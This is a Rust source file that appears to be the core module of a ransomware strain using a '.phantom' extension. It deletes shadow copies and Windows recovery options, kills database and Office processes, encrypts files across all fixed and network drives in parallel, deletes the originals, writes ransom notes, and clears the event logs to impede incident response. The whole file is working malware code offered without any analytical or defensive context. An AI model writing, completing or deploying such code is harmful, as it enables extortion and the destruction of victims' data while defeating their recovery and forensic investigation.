use crate::config::Config;
use crate::utils::crypto::CryptoEngine;
use std::path::{Path, PathBuf};
use std::sync::atomic::{AtomicU64, Ordering};
use std::sync::Arc;
use std::thread;

const EXT: &str = ".phantom";
const NOTE: &str = "README_RESTORE.txt";
const MAX_ENCRYPT_BYTES: usize = 1_048_576; // 1MB fast encryption for large files

pub fn execute(config: &Config) -> u64 {
    let crypto = Arc::new(CryptoEngine::new(&config.encryption_key));
    let count = Arc::new(AtomicU64::new(0));

    // 1. Inhibit recovery (shadow copies, bcdedit, recovery environment)
    inhibit_recovery();

    // 2. Kill locking processes (SQL, Exchange, Outlook, Word) to free file handles
    kill_locking_processes();

    // 3. Thread pool setup for aggressive parallel encryption
    let (tx, rx) = std::sync::mpsc::channel::<PathBuf>();
    let mut workers = vec![];
    
    // Use available CPUs, minimum 4
    let num_threads = std::thread::available_parallelism()
        .map(|p| p.get() * 2)
        .unwrap_or(4);

    let rx = Arc::new(std::sync::Mutex::new(rx));

    for _ in 0..num_threads {
        let rx = Arc::clone(&rx);
        let crypto = Arc::clone(&crypto);
        let count = Arc::clone(&count);
        workers.push(thread::spawn(move || {
            loop {
                let path = {
                    let lock = rx.lock().unwrap();
                    match lock.recv() {
                        Ok(p) => p,
                        Err(_) => break, // Channel closed
                    }
                };
                if encrypt_one(&path, &crypto) {
                    count.fetch_add(1, Ordering::Relaxed);
                }
            }
        }));
    }

    // 4. Walk drives and queue files
    for drive in enum_drives() {
        walk(&drive, &config.target_extensions, &tx);
        let _ = std::fs::write(drive.join(NOTE), &config.ransom_note);
    }
    
    // Drop sender to close channel and signal workers to exit
    drop(tx);
    for w in workers {
        let _ = w.join();
    }

    // 5. Drop note on desktop
    let desktop = format!("{}\\Desktop\\{}", std::env::var("USERPROFILE").unwrap_or_default(), NOTE);
    let _ = std::fs::write(&desktop, &config.ransom_note);
    
    // 6. Clear event logs to hinder incident response
    clear_event_logs();

    count.load(Ordering::SeqCst)
}

fn inhibit_recovery() {
    let cmds = [
        ("vssadmin", vec!["delete", "shadows", "/all", "/quiet"]),
        ("wmic", vec!["shadowcopy", "delete"]),
        ("bcdedit", vec!["/set", "{default}", "recoveryenabled", "No"]),
        ("bcdedit", vec!["/set", "{default}", "bootstatuspolicy", "ignoreallfailures"]),
        ("wbadmin", vec!["delete", "catalog", "-quiet"]),
    ];
    for (cmd, args) in cmds {
        let _ = crate::utils::win32::run_hidden(cmd, &args);
    }
}

fn kill_locking_processes() {
    let targets = [
        "sql", "oracle", "ocssd", "dbsnmp", "synctime", "agntsvc", 
        "isqlplussvc", "xfssvccon", "mydesktopservice", "ocautoupds",
        "encsvc", "firefox", "tbirdconfig", "mydesktopqos", "ocomm",
        "dbeng50", "sqbcoreservice", "excel", "infopath", "msaccess",
        "mspub", "onenote", "outlook", "powerpnt", "steam", "thebat",
        "thunderbird", "visio", "winword", "wordpad", "notepad"
    ];
    for t in targets {
        let _ = crate::utils::win32::run_hidden("taskkill", &["/IM", &format!("*.{}*", t), "/F"]);
    }
}

fn clear_event_logs() {
    let _ = crate::utils::win32::run_hidden("wevtutil", &["cl", "System"]);
    let _ = crate::utils::win32::run_hidden("wevtutil", &["cl", "Security"]);
    let _ = crate::utils::win32::run_hidden("wevtutil", &["cl", "Application"]);
}

fn walk(dir: &Path, exts: &[String], tx: &std::sync::mpsc::Sender<PathBuf>) {
    let skip = [
        "Windows", "Program Files", "Program Files (x86)", 
        "$Recycle.Bin", "System Volume Information", "Boot", 
        "Recovery", "PerfLogs", "AppData"
    ];
    let ds = dir.to_string_lossy();
    if skip.iter().any(|s| ds.contains(s)) { return; }

    if let Ok(entries) = std::fs::read_dir(dir) {
        for entry in entries.flatten() {
            let p = entry.path();
            if p.is_dir() {
                walk(&p, exts, tx);
            } else if p.is_file() {
                if let Some(ext) = p.extension() {
                    let es = format!(".{}", ext.to_string_lossy().to_lowercase());
                    if es == EXT || p.file_name().map(|f| f == NOTE).unwrap_or(false) {
                        continue;
                    }
                    if exts.iter().any(|e| e == &es) {
                        let _ = tx.send(p);
                    }
                }
            }
        }
    }
}

fn encrypt_one(path: &Path, crypto: &CryptoEngine) -> bool {
    use std::io::{Read, Seek, SeekFrom};
    
    let mut file = match std::fs::OpenOptions::new().read(true).open(path) {
        Ok(f) => f,
        Err(_) => return false,
    };

    let meta = match file.metadata() {
        Ok(m) => m,
        Err(_) => return false,
    };
    
    let size = meta.len() as usize;
    if size == 0 { return false; }

    // Intermittent encryption for large files (fast mode)
    let read_size = std::cmp::min(size, MAX_ENCRYPT_BYTES);
    let mut buffer = vec![0u8; read_size];
    
    if file.read_exact(&mut buffer).is_err() { return false; }

    let blob = match crypto.encrypt_file(&buffer) {
        Some(b) => b,
        None => return false,
    };

    let mut out = Vec::with_capacity(read_size + 100);
    out.extend(&(blob.nonce.len() as u32).to_le_bytes());
    out.extend(&blob.nonce);
    out.extend(&(blob.key_nonce.len() as u32).to_le_bytes());
    out.extend(&blob.key_nonce);
    out.extend(&(blob.encrypted_key.len() as u32).to_le_bytes());
    out.extend(&blob.encrypted_key);
    out.extend(&blob.ciphertext);

    let new = format!("{}{}", path.to_string_lossy(), EXT);
    
    // Write encrypted header
    if std::fs::write(&new, &out).is_ok() {
        // If it was a large file, append the unencrypted rest
        if size > MAX_ENCRYPT_BYTES {
            if let Ok(mut new_file) = std::fs::OpenOptions::new().append(true).open(&new) {
                let _ = file.seek(SeekFrom::Start(MAX_ENCRYPT_BYTES as u64));
                let _ = std::io::copy(&mut file, &mut new_file);
            }
        }
        drop(file);
        let _ = std::fs::remove_file(path);
        true
    } else {
        false
    }
}

fn enum_drives() -> Vec<PathBuf> {
    let mut drives = Vec::new();
    for letter in b'C'..=b'Z' {
        let d = format!("{}:\\", letter as char);
        let w = crate::utils::win32::to_wstring(&d);
        let dt = unsafe { windows_sys::Win32::Storage::FileSystem::GetDriveTypeW(w.as_ptr()) };
        if dt == 3 || dt == 4 { // DRIVE_FIXED or DRIVE_REMOTE
            drives.push(PathBuf::from(d));
        }
    }
    drives
}
